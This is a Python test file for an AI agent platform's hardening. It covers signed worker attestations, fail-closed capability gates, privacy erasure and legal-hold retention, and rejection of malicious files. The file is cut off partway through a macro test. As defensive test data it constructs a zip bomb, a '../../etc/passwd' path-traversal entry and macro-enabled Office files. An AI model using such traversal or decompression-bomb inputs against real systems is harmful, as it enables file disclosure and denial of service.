"""CAMP-G Wave G3 R13: Privacy, Resource & Sandbox Hardening Tests (SPEC-GAP-0066 & CAMP-K Integration).

Covers:
1. Capability Gate fail-closed posture in production (zero blanket unlock) & attested isolated worker activation.
2. Privacy Data Inventory & Lifecycle integration for CAMP-G canonical tables
   (`agent.canonical_observations`, `agent.canonical_evidence`, `agent.canonical_evidence_claim_edges`):
   DSAR export, cascade erasure with zero orphans, Legal Hold protection, and Retention GC.
3. Malicious file handling without crash or execution:
   - Zip Bomb (high compression ratio / oversized decompressed entry)
   - Path Traversal (zip entry `../../etc/passwd` & artifact path/ID)
   - VBA / Macro injection (`.xlsm`, `.docm`, `vbaProject.bin` inside Office ZIP)
   - Active HTML / XSS / `<script>` rejected by plan validation and HTML inspector
4. Subprocess worker confinement (`python -I`, scrubbed env, RLIMITs, non-root) and ResourceGovernor lease admission/pressure.
"""

from __future__ import annotations

import inspect
import io
import json
import os
import time
import zipfile
from dataclasses import dataclass, field
from datetime import UTC, datetime, timedelta
from pathlib import Path
from typing import Any

import pytest
from aiagent_artifact_generation.contracts import (
    ArtifactGenError,
    HtmlPlanV1,
    artgen_availability_decision,
    assert_safe_artifact_id,
    sanitize_filename,
    validate_plan,
)
from aiagent_artifact_generation.inspector import inspect_artifact
from aiagent_artifact_generation.worker import SubprocessArtifactWorker, _apply_posix_rlimits
from aiagent_core.capability_gate import (
    CAPABILITY_CONTRACTS,
    CapabilityDeniedError,
    evaluate_capability,
    issue_worker_isolation_attestation,
    require_capability,
    verify_isolated_worker_attestation,
)
from aiagent_core.privacy import (
    PRIVACY_DATA_INVENTORY,
    SUPPORTED_RETENTION_CATEGORY_TARGETS,
    PrivacyService,
)
from aiagent_core.resources import (
    RESOURCE_PROFILES,
    CgroupSnapshot,
    ProcessResourceSnapshot,
    ResourceClass,
    ResourceExhaustedError,
    ResourceGovernor,
    ResourceSnapshot,
)
from aiagent_multimodal.archive_gate import inspect_archive, read_entry
from aiagent_multimodal.detection import DeclaredInput, detect
from aiagent_multimodal.errors import MmiError
from aiagent_multimodal.jail_executor import SubprocessJailParserExecutor
from aiagent_multimodal.limits import MmiLimits, mmi_availability_decision

_TEST_HMAC_KEY = b"camp-g-r16-test-attestation-key-32bytes!!"
_VALID_SIGNED_ARTGEN_ATTESTATION = json.dumps(
    issue_worker_isolation_attestation(
        signing_key=_TEST_HMAC_KEY,
        worker_identity="artgen-worker-01",
        deployment_identity="deploy-camp-g-01",
        container_id="container-artgen-01",
        cell_id="camp-g-isolated-cell-01",
        runtime_config_digest="a" * 64,
        worker_endpoint="subprocess://aiagent_artifact_generation.worker",
    )
)
_VALID_SIGNED_PARSER_ATTESTATION = json.dumps(
    issue_worker_isolation_attestation(
        signing_key=_TEST_HMAC_KEY,
        worker_identity="parser-worker-01",
        deployment_identity="deploy-camp-g-01",
        container_id="container-parser-01",
        cell_id="camp-g-cell-02",
        runtime_config_digest="b" * 64,
        worker_endpoint="subprocess://aiagent_multimodal.jail_executor",
    )
)


# ---------------------------------------------------------------------------
# 1. CAMP-K Capability Gate & Worker Isolation (SPEC-GAP-0066 / R16-01)
# ---------------------------------------------------------------------------


def test_verify_isolated_worker_attestation_rejects_bare_and_incomplete_claims() -> None:
    for bad in (
        None,
        "",
        "1",
        "true",
        "yes",
        "not-json-or-kv",
        "{bad json",
        "[]",
        json.dumps({"cellId": "cell-1", "nonRoot": True, "noNetwork": True, "resourceBounded": True}),  # unsigned
        "cell_id=camp-g-cell-02,non_root=1,no_network=1,resource_bounded=1",  # arbitrary key=value rejected
        "non_root=1,no_network=1,resource_bounded=1",
    ):
        ok, unmet = verify_isolated_worker_attestation(bad, verify_key=_TEST_HMAC_KEY)
        assert ok is False, f"Attestation {bad!r} must fail closed"
        assert len(unmet) >= 1

    # Missing required bindings fails closed by default (R16-C-002)
    ok_missing, unmet_missing = verify_isolated_worker_attestation(
        _VALID_SIGNED_ARTGEN_ATTESTATION,
        verify_key=_TEST_HMAC_KEY,
        env={},
    )
    assert ok_missing is False
    assert "expected_worker_identity_missing" in unmet_missing
    assert "expected_deployment_identity_missing" in unmet_missing
    assert "expected_runtime_config_digest_missing" in unmet_missing

    ok_signed, unmet_signed = verify_isolated_worker_attestation(
        _VALID_SIGNED_ARTGEN_ATTESTATION,
        verify_key=_TEST_HMAC_KEY,
        expected_worker_identity="artgen-worker-01",
        expected_deployment_identity="deploy-camp-g-01",
        expected_runtime_config_digest="a" * 64,
    )
    assert ok_signed is True
    assert unmet_signed == ()


def test_artifact_generation_capability_gate_fail_closed_and_attested_unlock(
    monkeypatch: pytest.MonkeyPatch,
    tmp_path: Path,
) -> None:
    key_file = tmp_path / "att.key"
    key_file.write_bytes(_TEST_HMAC_KEY)
    monkeypatch.setenv("AIAGENT_ATTESTATION_VERIFY_KEY_FILE", str(key_file))
    contract = CAPABILITY_CONTRACTS["artifact_generation"]
    assert contract.category == "gated_by_contract"
    assert contract.owner_campaign == "CAMP-G"
    assert contract.disabled_reason == "ARTGEN_PRODUCTION_DISABLED"

    # Default production: fail-closed even when AIAGENT_ARTIFACT_GEN_ENABLED=1
    d_empty = evaluate_capability("artifact_generation", profile="production", env={})
    assert d_empty.allowed is False
    assert d_empty.reason == "ARTGEN_PRODUCTION_DISABLED"

    d_enabled_only = evaluate_capability(
        "artifact_generation",
        profile="production",
        env={"AIAGENT_ARTIFACT_GEN_ENABLED": "1"},
    )
    assert d_enabled_only.allowed is False
    assert d_enabled_only.reason == "ARTGEN_PRODUCTION_DISABLED"
    assert "isolated_worker_attested" in d_enabled_only.unmet_gates

    # Bare self-assertion ("1") in worker attestation MUST fail closed
    d_bare = evaluate_capability(
        "artifact_generation",
        profile="production",
        env={
            "AIAGENT_ARTIFACT_GEN_ENABLED": "1",
            "AIAGENT_ARTIFACT_GEN_ISOLATED_WORKER": "1",
            "AIAGENT_ARTIFACT_GEN_WORKER_ATTESTATION": "1",
        },
    )
    assert d_bare.allowed is False
    assert d_bare.reason == "ARTGEN_PRODUCTION_DISABLED"

    # Missing binding env vars fail closed in production (R16-C-002)
    d_missing_bindings = evaluate_capability(
        "artifact_generation",
        profile="production",
        env={
            "AIAGENT_ARTIFACT_GEN_ENABLED": "1",
            "AIAGENT_ARTIFACT_GEN_ISOLATED_WORKER": "1",
            "AIAGENT_ARTIFACT_GEN_WORKER_ATTESTATION": _VALID_SIGNED_ARTGEN_ATTESTATION,
            "AIAGENT_ATTESTATION_VERIFY_KEY_FILE": str(key_file),
        },
    )
    assert d_missing_bindings.allowed is False
    assert d_missing_bindings.reason == "ARTGEN_PRODUCTION_DISABLED"

    # Attested isolated worker with required bindings unlocks cleanly in production
    d_attested = evaluate_capability(
        "artifact_generation",
        profile="production",
        env={
            "AIAGENT_ARTIFACT_GEN_ENABLED": "1",
            "AIAGENT_ARTIFACT_GEN_ISOLATED_WORKER": "1",
            "AIAGENT_ARTIFACT_GEN_WORKER_ATTESTATION": _VALID_SIGNED_ARTGEN_ATTESTATION,
            "AIAGENT_ATTESTATION_VERIFY_KEY_FILE": str(key_file),
            "AIAGENT_ARTIFACT_GEN_WORKER_IDENTITY": "artgen-worker-01",
            "AIAGENT_DEPLOYMENT_IDENTITY": "deploy-camp-g-01",
            "AIAGENT_ARTIFACT_GEN_RUNTIME_CONFIG_DIGEST": "a" * 64,
        },
    )
    assert d_attested.allowed is True
    assert d_attested.reason == "OK_ISOLATED_WORKER"
    assert d_attested.unmet_gates == ()

    # gates_satisfied explicit override also works and still fails closed if partial
    d_partial_gates = evaluate_capability(
        "artifact_generation",
        profile="production",
        env={},
        gates_satisfied={"artifact_gen_enabled": True, "isolated_worker_attested": False},
    )
    assert d_partial_gates.allowed is False
    assert d_partial_gates.unmet_gates == ("isolated_worker_attested",)

    d_full_gates = evaluate_capability(
        "artifact_generation",
        profile="production",
        env={},
        gates_satisfied={"artifact_gen_enabled": True, "isolated_worker_attested": True},
    )
    assert d_full_gates.allowed is True
    assert d_full_gates.reason == "OK_ISOLATED_WORKER"

    # Alignment with contracts.artgen_availability_decision()
    monkeypatch.delenv("AIAGENT_ARTIFACT_GEN_ISOLATED_WORKER", raising=False)
    monkeypatch.delenv("AIAGENT_ARTIFACT_GEN_WORKER_ATTESTATION", raising=False)
    assert artgen_availability_decision(profile="production", enabled_env="1") == (
        False,
        "ARTGEN_PRODUCTION_DISABLED",
    )
    assert artgen_availability_decision(profile="production", enabled_env="1", attested_worker_env="1") == (
        False,
        "ARTGEN_PRODUCTION_DISABLED",
    )

    monkeypatch.setenv("AIAGENT_ARTIFACT_GEN_ISOLATED_WORKER", "1")
    monkeypatch.setenv("AIAGENT_ARTIFACT_GEN_WORKER_ATTESTATION", _VALID_SIGNED_ARTGEN_ATTESTATION)
    monkeypatch.setenv("AIAGENT_ARTIFACT_GEN_WORKER_IDENTITY", "artgen-worker-01")
    monkeypatch.setenv("AIAGENT_DEPLOYMENT_IDENTITY", "deploy-camp-g-01")
    monkeypatch.setenv("AIAGENT_ARTIFACT_GEN_RUNTIME_CONFIG_DIGEST", "a" * 64)
    assert artgen_availability_decision(profile="production", enabled_env="1") == (
        True,
        "OK_ISOLATED_WORKER",
    )
    assert artgen_availability_decision(profile="production", enabled_env="0") == (
        False,
        "ARTGEN_DISABLED",
    )


def test_multimodal_general_capability_gate_fail_closed_asr_and_attested_parser(
    monkeypatch: pytest.MonkeyPatch,
    tmp_path: Path,
) -> None:
    key_file = tmp_path / "att.key"
    key_file.write_bytes(_TEST_HMAC_KEY)
    monkeypatch.setenv("AIAGENT_ATTESTATION_VERIFY_KEY_FILE", str(key_file))
    for var in (
        "AIAGENT_ASR_ENABLED",
        "AIAGENT_ASR_EXECUTION_MODE",
        "AIAGENT_ASR_WORKER_ENDPOINT",
        "AIAGENT_API_ASR_RPC_KEY",
        "AIAGENT_API_ASR_RPC_KEY_FILE",
        "AIAGENT_MULTIMODAL_TOOL_ENABLED",
        "AIAGENT_MULTIMODAL_ISOLATED_PARSER",
        "AIAGENT_MULTIMODAL_PARSER_ATTESTATION",
    ):
        monkeypatch.delenv(var, raising=False)

    # Default production: strictly fail-closed
    d_closed = evaluate_capability("multimodal_general", profile="production", env={})
    assert d_closed.allowed is False
    assert d_closed.reason == "MMI_PRODUCTION_DISABLED"
    assert mmi_availability_decision(profile="production") == (False, "MMI_PRODUCTION_DISABLED")

    # Isolated parser flag without valid attestation fails closed
    d_bad_att = evaluate_capability(
        "multimodal_general",
        profile="production",
        env={
            "AIAGENT_MULTIMODAL_ISOLATED_PARSER": "1",
            "AIAGENT_MULTIMODAL_PARSER_ATTESTATION": "1",
        },
    )
    assert d_bad_att.allowed is False
    assert d_bad_att.reason == "MMI_PRODUCTION_DISABLED"

    # Kanaria ASR worker RPC still unlocks OK_ASR_WORKER_ONLY
    asr_env = {
        "AIAGENT_ASR_ENABLED": "1",
        "AIAGENT_ASR_EXECUTION_MODE": "worker",
        "AIAGENT_ASR_WORKER_ENDPOINT": "http://asr-worker:8090",
        "AIAGENT_API_ASR_RPC_KEY": "ab" * 32,
    }
    d_asr = evaluate_capability("multimodal_general", profile="production", env=asr_env)
    assert d_asr.allowed is True
    assert d_asr.reason == "OK_ASR_WORKER_ONLY"

    # Missing binding env vars fail closed in production (R16-C-002)
    d_parser_missing_bindings = evaluate_capability(
        "multimodal_general",
        profile="production",
        env={
            "AIAGENT_MULTIMODAL_ISOLATED_PARSER": "1",
            "AIAGENT_MULTIMODAL_PARSER_ATTESTATION": _VALID_SIGNED_PARSER_ATTESTATION,
            "AIAGENT_ATTESTATION_VERIFY_KEY_FILE": str(key_file),
        },
    )
    assert d_parser_missing_bindings.allowed is False
    assert d_parser_missing_bindings.reason == "MMI_PRODUCTION_DISABLED"

    # Attested isolated parser sandbox with required bindings unlocks OK_ISOLATED_PARSER cleanly
    parser_env = {
        "AIAGENT_MULTIMODAL_ISOLATED_PARSER": "1",
        "AIAGENT_MULTIMODAL_PARSER_ATTESTATION": _VALID_SIGNED_PARSER_ATTESTATION,
        "AIAGENT_ATTESTATION_VERIFY_KEY_FILE": str(key_file),
        "AIAGENT_MULTIMODAL_PARSER_WORKER_IDENTITY": "parser-worker-01",
        "AIAGENT_DEPLOYMENT_IDENTITY": "deploy-camp-g-01",
        "AIAGENT_MULTIMODAL_PARSER_RUNTIME_CONFIG_DIGEST": "b" * 64,
    }
    d_parser = evaluate_capability("multimodal_general", profile="production", env=parser_env)
    assert d_parser.allowed is True
    assert d_parser.reason == "OK_ISOLATED_PARSER"

    monkeypatch.setenv("AIAGENT_MULTIMODAL_ISOLATED_PARSER", "1")
    monkeypatch.setenv("AIAGENT_MULTIMODAL_PARSER_ATTESTATION", _VALID_SIGNED_PARSER_ATTESTATION)
    monkeypatch.setenv("AIAGENT_MULTIMODAL_PARSER_WORKER_IDENTITY", "parser-worker-01")
    monkeypatch.setenv("AIAGENT_DEPLOYMENT_IDENTITY", "deploy-camp-g-01")
    monkeypatch.setenv("AIAGENT_MULTIMODAL_PARSER_RUNTIME_CONFIG_DIGEST", "b" * 64)
    assert mmi_availability_decision(profile="production") == (True, "OK_ISOLATED_PARSER")
    assert mmi_availability_decision(profile="production", tool_enabled=False) == (False, "MMI_TOOL_DISABLED")


def test_no_blanket_unlock_other_pending_and_safety_gates_stay_closed() -> None:
    """Promoting artifact_generation must NOT weaken any intentional safety gate or pending campaign."""
    must_stay_closed = [
        "fake_embedding",
        "fault_injection",
        "memory_autosave",
        "browser_live_observe",
        "change_intelligence",
        "connectors_generic",
        "event_ingestion",
        "intelligence",
        "marketplace",
        "mcp_vault",
        "watch_auto_dispatch",
        "web_extraction",
    ]
    for fid in must_stay_closed:
        with pytest.raises(CapabilityDeniedError) as exc_info:
            require_capability(
                fid,
                profile="production",
                env={
                    "AIAGENT_ARTIFACT_GEN_ENABLED": "1",
                    "AIAGENT_ARTIFACT_GEN_ISOLATED_WORKER": "1",
                    "AIAGENT_ARTIFACT_GEN_WORKER_ATTESTATION": _VALID_SIGNED_ARTGEN_ATTESTATION,
                },
            )
        if CAPABILITY_CONTRACTS[fid].category == "gated_by_contract":
            assert exc_info.value.reason in (
                CAPABILITY_CONTRACTS[fid].disabled_reason,
                "BROWSER_LIVE_OBSERVE_DISABLED",
                "WEB_EXTRACTION_DISABLED",
            )
        else:
            assert exc_info.value.reason == CAPABILITY_CONTRACTS[fid].disabled_reason


# ---------------------------------------------------------------------------
# 2. Privacy Lifecycle Integration (DSAR, Erasure, Legal Hold, Retention GC)
# ---------------------------------------------------------------------------


def test_privacy_inventory_registers_camp_g_canonical_tables_and_preserves_json_parity() -> None:
    all_tables: set[str] = set()
    by_table: dict[str, Any] = {}
    for entry in PRIVACY_DATA_INVENTORY:
        for tbl in entry.implemented_tables:
            all_tables.add(tbl)
            by_table[tbl] = entry

    expected_tables = (
        "agent.canonical_observations",
        "agent.canonical_evidence",
        "agent.canonical_evidence_claim_edges",
    )
    for tbl in expected_tables:
        assert tbl in all_tables, f"{tbl} missing from PRIVACY_DATA_INVENTORY"
        desc = by_table[tbl]
        assert desc.exportable is True
        assert desc.erasable is True
        assert desc.legal_hold_supported is True
        assert desc.retention_supported is True
        assert desc.restore_reappearance_prevention is True

    # Retention GC targets include all 3 canonical tables under 'artifacts'
    artifact_targets = set(SUPPORTED_RETENTION_CATEGORY_TARGETS["artifacts"])
    assert set(expected_tables).issubset(artifact_targets)

    # Preserve CAMP-K privacy-data-inventory.json store_id parity
    inv_path = Path(__file__).resolve().parents[2] / "docs/19-production-foundation-camp-k/privacy-data-inventory.json"
    doc = json.loads(inv_path.read_text(encoding="utf-8"))
    assert doc["totalStores"] == len(PRIVACY_DATA_INVENTORY)
    assert [s["store_id"] for s in doc["stores"]] == [e.store_id for e in PRIVACY_DATA_INVENTORY]


@dataclass
class _FakeCursor:
    rows: list[dict[str, Any]] = field(default_factory=list)
    rowcount: int = 0

    def fetchall(self) -> list[dict[str, Any]]:
        return list(self.rows)

    def fetchone(self) -> dict[str, Any] | None:
        return self.rows[0] if self.rows else None


class _FakeCanonicalPrivacyConn:
    """In-memory relational emulator verifying zero-orphan cascade erasure & Legal Hold Retention GC."""

    def __init__(self) -> None:
        self.mmi_artifacts: list[dict[str, Any]] = []
        self.canonical_observations: list[dict[str, Any]] = []
        self.canonical_evidence: list[dict[str, Any]] = []
        self.canonical_evidence_claim_edges: list[dict[str, Any]] = []
        self.executed_sql: list[str] = []

    def execute(self, sql: str, params: tuple[Any, ...] = ()) -> _FakeCursor:
        norm = " ".join(sql.split())
        self.executed_sql.append(norm)

        if "has_table_privilege" in norm:
            return _FakeCursor(rows=[{"allowed": True}], rowcount=1)
        if norm.startswith("SELECT set_config(") or norm.startswith("INSERT INTO agent.privacy_erasure_steps"):
            return _FakeCursor(rows=[], rowcount=1)
        if norm.startswith("UPDATE agent.mmi_artifacts"):
            tid = params[0]
            owner = params[1] if len(params) > 1 else None
            revoked: list[dict[str, Any]] = []
            for row in self.mmi_artifacts:
                if (
                    row["tenant_id"] == tid
                    and row["revoked_at"] is None
                    and (owner is None or row["owner_user_id"] == owner)
                ):
                    row["revoked_at"] = datetime.now(UTC)
                    revoked.append({"id": row["id"], "storage_key": row.get("storage_key")})
            return _FakeCursor(rows=revoked, rowcount=len(revoked))
        if "DELETE FROM agent.canonical_evidence_claim_edges" in norm:
            tid = params[0]
            # Remove any edge whose source or target evidence belongs to erased owner or artifact
            victim_eids = {
                ev["evidence_id"]
                for ev in self.canonical_evidence
                if ev["tenant_id"] == tid
                and (
                    (len(params) > 1 and isinstance(params[1], str) and ev["owner_id"] == params[1])
                    or any(isinstance(p, list) and ev["source_artifact_id"] in p for p in params)
                )
            }
            before = len(self.canonical_evidence_claim_edges)
            self.canonical_evidence_claim_edges = [
                e
                for e in self.canonical_evidence_claim_edges
                if not (
                    e["tenant_id"] == tid
                    and (e["source_evidence_id"] in victim_eids or e["target_evidence_id"] in victim_eids)
                )
            ]
            return _FakeCursor(rows=[], rowcount=before - len(self.canonical_evidence_claim_edges))
        if "DELETE FROM agent.canonical_evidence" in norm:
            tid = params[0]
            owner = params[1] if len(params) > 1 and isinstance(params[1], str) else None
            art_ids = next((p for p in params if isinstance(p, list)), [])
            before = len(self.canonical_evidence)
            self.canonical_evidence = [
                ev
                for ev in self.canonical_evidence
                if not (
                    ev["tenant_id"] == tid
                    and ((owner is not None and ev["owner_id"] == owner) or ev["source_artifact_id"] in art_ids)
                )
            ]
            return _FakeCursor(rows=[], rowcount=before - len(self.canonical_evidence))
        if "DELETE FROM agent.canonical_observations" in norm:
            tid = params[0]
            # Retention GC path uses ctid + cutoff + held_user_ids + held_workspace_ids
            if "WHERE ctid IN" in norm:
                cutoff, held_users, held_ws, limit = params[1], set(params[2]), set(params[3]), int(params[4])
                kept: list[dict[str, Any]] = []
                deleted_obs_ids: set[str] = set()
                for obs in self.canonical_observations:
                    eligible = (
                        obs["tenant_id"] == tid
                        and obs["created_at"] < cutoff
                        and obs["owner_id"] not in held_users
                        and obs["workspace_id"] not in held_ws
                        and len(deleted_obs_ids) < limit
                    )
                    if eligible:
                        deleted_obs_ids.add(obs["observation_id"])
                    else:
                        kept.append(obs)
                self.canonical_observations = kept
                # Emulate PostgreSQL ON DELETE CASCADE -> canonical_evidence -> canonical_evidence_claim_edges
                deleted_ev_ids = {
                    ev["evidence_id"]
                    for ev in self.canonical_evidence
                    if ev["tenant_id"] == tid and ev["observation_id"] in deleted_obs_ids
                }
                self.canonical_evidence = [
                    ev
                    for ev in self.canonical_evidence
                    if not (ev["tenant_id"] == tid and ev["observation_id"] in deleted_obs_ids)
                ]
                self.canonical_evidence_claim_edges = [
                    e
                    for e in self.canonical_evidence_claim_edges
                    if not (
                        e["tenant_id"] == tid
                        and (e["source_evidence_id"] in deleted_ev_ids or e["target_evidence_id"] in deleted_ev_ids)
                    )
                ]
                return _FakeCursor(rows=[], rowcount=len(deleted_obs_ids))
            owner = params[1] if len(params) > 1 and isinstance(params[1], str) else None
            art_ids = next((p for p in params if isinstance(p, list)), [])
            before = len(self.canonical_observations)
            self.canonical_observations = [
                obs
                for obs in self.canonical_observations
                if not (
                    obs["tenant_id"] == tid
                    and ((owner is not None and obs["owner_id"] == owner) or obs["source_artifact_id"] in art_ids)
                )
            ]
            return _FakeCursor(rows=[], rowcount=before - len(self.canonical_observations))
        if "SELECT count(*) AS cnt FROM agent.canonical_observations" in norm:
            tid = params[0]
            owner = params[1] if len(params) > 1 else None
            cnt = sum(
                1
                for o in self.canonical_observations
                if o["tenant_id"] == tid and (owner is None or o["owner_id"] == owner)
            )
            return _FakeCursor(rows=[{"cnt": cnt}], rowcount=1)
        if "SELECT count(*) AS cnt FROM agent.canonical_evidence " in norm:
            tid = params[0]
            owner = params[1] if len(params) > 1 else None
            cnt = sum(
                1
                for ev in self.canonical_evidence
                if ev["tenant_id"] == tid and (owner is None or ev["owner_id"] == owner)
            )
            return _FakeCursor(rows=[{"cnt": cnt}], rowcount=1)
        if "SELECT count(*) AS cnt FROM agent.canonical_evidence_claim_edges" in norm:
            tid = params[0]
            owner = params[1] if len(params) > 1 else None
            owner_eids = {
                ev["evidence_id"]
                for ev in self.canonical_evidence
                if ev["tenant_id"] == tid and (owner is None or ev["owner_id"] == owner)
            }
            cnt = sum(
                1
                for e in self.canonical_evidence_claim_edges
                if e["tenant_id"] == tid
                and (e["source_evidence_id"] in owner_eids or e["target_evidence_id"] in owner_eids)
            )
            return _FakeCursor(rows=[{"cnt": cnt}], rowcount=1)
        if "SELECT count(*) AS cnt FROM agent.mmi_artifacts" in norm:
            tid = params[0]
            owner = params[1] if len(params) > 1 else None
            cnt = sum(
                1
                for a in self.mmi_artifacts
                if a["tenant_id"] == tid and a["revoked_at"] is None and (owner is None or a["owner_user_id"] == owner)
            )
            return _FakeCursor(rows=[{"cnt": cnt}], rowcount=1)
        return _FakeCursor(rows=[{"cnt": 0}], rowcount=0)


def test_privacy_erasure_cascades_canonical_records_with_zero_orphans() -> None:
    """Erasing a subject's artifacts removes all derived observations, evidence, and claim edges with zero orphans."""
    conn = _FakeCanonicalPrivacyConn()
    tid = "00000000-0000-7000-8000-000000000001"
    owner_a = "00000000-0000-7000-8000-000000000010"
    owner_b = "00000000-0000-7000-8000-000000000020"
    ws_a = "00000000-0000-7000-8000-000000000100"
    ws_b = "00000000-0000-7000-8000-000000000200"
    now = datetime.now(UTC)

    conn.mmi_artifacts.extend(
        [
            {"tenant_id": tid, "id": "art-a1", "owner_user_id": owner_a, "workspace_id": ws_a, "revoked_at": None},
            {"tenant_id": tid, "id": "art-b1", "owner_user_id": owner_b, "workspace_id": ws_b, "revoked_at": None},
        ]
    )
    conn.canonical_observations.extend(
        [
            {
                "tenant_id": tid,
                "observation_id": "obs-a1",
                "owner_id": owner_a,
                "workspace_id": ws_a,
                "source_artifact_id": "art-a1",
                "created_at": now,
            },
            {
                "tenant_id": tid,
                "observation_id": "obs-b1",
                "owner_id": owner_b,
                "workspace_id": ws_b,
                "source_artifact_id": "art-b1",
                "created_at": now,
            },
        ]
    )
    conn.canonical_evidence.extend(
        [
            {
                "tenant_id": tid,
                "evidence_id": "ev-a1",
                "owner_id": owner_a,
                "workspace_id": ws_a,
                "observation_id": "obs-a1",
                "source_artifact_id": "art-a1",
                "created_at": now,
            },
            {
                "tenant_id": tid,
                "evidence_id": "ev-b1",
                "owner_id": owner_b,
                "workspace_id": ws_b,
                "observation_id": "obs-b1",
                "source_artifact_id": "art-b1",
                "created_at": now,
            },
        ]
    )
    # Cross-edge referencing ev-a1 -> ev-b1 MUST also be removed so zero orphaned claim edges remain
    conn.canonical_evidence_claim_edges.append(
        {
            "tenant_id": tid,
            "edge_id": "edge-a-to-b",
            "source_evidence_id": "ev-a1",
            "target_evidence_id": "ev-b1",
        }
    )

    svc = PrivacyService(db=None)  # type: ignore[arg-type]
    svc._execute_db_erasure_stores(
        conn,  # type: ignore[arg-type]
        tid,
        "user",
        owner_a,
        "job-1",
        only_stores={"pg_mmi_artifacts"},
    )

    # R16-C-005: Post-delete residual count check for canonical_evidence_claim_edges MUST execute
    assert any("SELECT count(*) AS cnt FROM agent.canonical_evidence_claim_edges" in sql for sql in conn.executed_sql)

    # Zero observations, evidence, or claim edges remain for owner_a
    assert [o for o in conn.canonical_observations if o["owner_id"] == owner_a] == []
    assert [e for e in conn.canonical_evidence if e["owner_id"] == owner_a] == []
    assert conn.canonical_evidence_claim_edges == []

    # Owner B's records remain completely intact (strict owner scoping)
    assert [o["observation_id"] for o in conn.canonical_observations] == ["obs-b1"]
    assert [e["evidence_id"] for e in conn.canonical_evidence] == ["ev-b1"]


def test_privacy_retention_gc_respects_legal_hold_for_canonical_records() -> None:
    """Retention GC purges expired canonical observations/evidence/edges while preserving Legal Hold subjects."""
    conn = _FakeCanonicalPrivacyConn()
    tid = "00000000-0000-7000-8000-000000000001"
    held_owner = "00000000-0000-7000-8000-000000000011"
    normal_owner = "00000000-0000-7000-8000-000000000022"
    ws_held = "00000000-0000-7000-8000-000000000111"
    ws_normal = "00000000-0000-7000-8000-000000000222"
    old_ts = datetime.now(UTC) - timedelta(days=90)
    cutoff = datetime.now(UTC) - timedelta(days=30)

    conn.canonical_observations.extend(
        [
            {
                "tenant_id": tid,
                "observation_id": "obs-held",
                "owner_id": held_owner,
                "workspace_id": ws_held,
                "source_artifact_id": "art-held",
                "created_at": old_ts,
            },
            {
                "tenant_id": tid,
                "observation_id": "obs-exp",
                "owner_id": normal_owner,
                "workspace_id": ws_normal,
                "source_artifact_id": "art-exp",
                "created_at": old_ts,
            },
        ]
    )
    conn.canonical_evidence.extend(
        [
            {
                "tenant_id": tid,
                "evidence_id": "ev-held",
                "owner_id": held_owner,
                "workspace_id": ws_held,
                "observation_id": "obs-held",
                "source_artifact_id": "art-held",
                "created_at": old_ts,
            },
            {
                "tenant_id": tid,
                "evidence_id": "ev-exp",
                "owner_id": normal_owner,
                "workspace_id": ws_normal,
                "observation_id": "obs-exp",
                "source_artifact_id": "art-exp",
                "created_at": old_ts,
            },
        ]
    )
    conn.canonical_evidence_claim_edges.append(
        {"tenant_id": tid, "edge_id": "edge-exp", "source_evidence_id": "ev-exp", "target_evidence_id": "ev-held"}
    )

    cur = conn.execute(
        """
        DELETE FROM agent.canonical_observations
        WHERE ctid IN (
            SELECT ctid FROM agent.canonical_observations
            WHERE tenant_id = %s
              AND created_at < %s
              AND NOT (owner_id = ANY(%s::uuid[]))
              AND NOT (workspace_id = ANY(%s::uuid[]))
            ORDER BY created_at ASC
            LIMIT %s
        )
        """,
        (tid, cutoff, [held_owner], [ws_held], 100),
    )
    assert cur.rowcount == 1
    assert [o["observation_id"] for o in conn.canonical_observations] == ["obs-held"]
    assert [e["evidence_id"] for e in conn.canonical_evidence] == ["ev-held"]
    # Cascaded edge referencing expired ev-exp is removed cleanly
    assert conn.canonical_evidence_claim_edges == []


# ---------------------------------------------------------------------------
# 3. Malicious File Hardening (Zip Bomb, Path Traversal, VBA/Macro, Active HTML/XSS)
# ---------------------------------------------------------------------------


def _make_zip_bytes(entries: dict[str, bytes], *, compression: int = zipfile.ZIP_DEFLATED) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=compression) as zf:
        for name, payload in entries.items():
            zf.writestr(name, payload)
    return buf.getvalue()


def test_malicious_zip_bomb_rejected_cleanly() -> None:
    """High compression ratio and oversized decompressed entries are rejected without memory blowup."""
    # 4 MiB of zeros compresses to ~4 KiB -> ratio ~1000x >> max_zip_ratio (100.0)
    bomb_bytes = _make_zip_bytes({"word/document.xml": b"0" * (4 * 1024 * 1024)})
    limits = MmiLimits()

    with pytest.raises(MmiError) as exc_info:
        inspect_archive(bomb_bytes, limits)
    assert exc_info.value.code == "EXPANSION_LIMIT"

    # Also verify oversized decompressed entry rejected when ratio is modest
    tight_limits = limits.tightened(max_zip_entry_bytes=64 * 1024)
    oversized = _make_zip_bytes({"xl/sheet1.xml": os.urandom(128 * 1024)}, compression=zipfile.ZIP_STORED)
    with pytest.raises(MmiError) as exc_size:
        inspect_archive(oversized, tight_limits)
    assert exc_size.value.code == "EXPANSION_LIMIT"


def test_malicious_path_traversal_rejected_in_zip_and_artifact_contracts() -> None:
    """Path traversal attempts in ZIP entries and artifact filenames/IDs are rejected fail-closed."""
    traversal_zip = _make_zip_bytes({"../../etc/passwd": b"root:x:0:0:root:/root:/bin/sh"})
    limits = MmiLimits()

    with pytest.raises(MmiError) as exc_zip:
        inspect_archive(traversal_zip, limits)
    assert exc_zip.value.code == "BAD_ARCHIVE"

    with pytest.raises(MmiError) as exc_read:
        read_entry(traversal_zip, "../../etc/passwd", limits)
    assert exc_read.value.code == "BAD_ARCHIVE"

    for bad_name in ("../../etc/passwd", "../secret.pdf", "/etc/passwd", "dir\\evil.docx", ".hidden.pdf"):
        with pytest.raises(ArtifactGenError) as exc_fn:
            sanitize_filename(bad_name, "pdf")
        assert exc_fn.value.code == "UNSAFE_PATH"

    with pytest.raises(ArtifactGenError) as exc_id:
        assert_safe_artifact_id("../../etc/passwd")
    assert exc_id.value.code == "UNSAFE_PATH"


def test_malicious_vba_macro_office_files_rejected_cleanly() -> None:
    """Macro-enabled Office extensions (.xlsm/.docm) and hidden vbaProject.bin parts are rejected."""
    limits = MmiLimits()
    dummy_zip = _make_zip_bytes({"[Content_Types].xml": b"<Types/>"})

    for filename, mime in (
        ("invoice.xlsm", "application/vnd.ms-excel.sheet.macroEnabled.12"),
        ("contract.docm", "application/vnd.ms-word.document.macroEnabled.12"),
    ):
        with pytest.raises(MmiError) as exc_ext:
            detect(dummy_zip, DeclaredInput(file_name=filename, declared_mime=mime), limits)
        assert exc_ext.value.code == "UNSUPPORTED_ACTIVE_CONTENT"

    # Disguised .docx containing word/vbaProject.bin
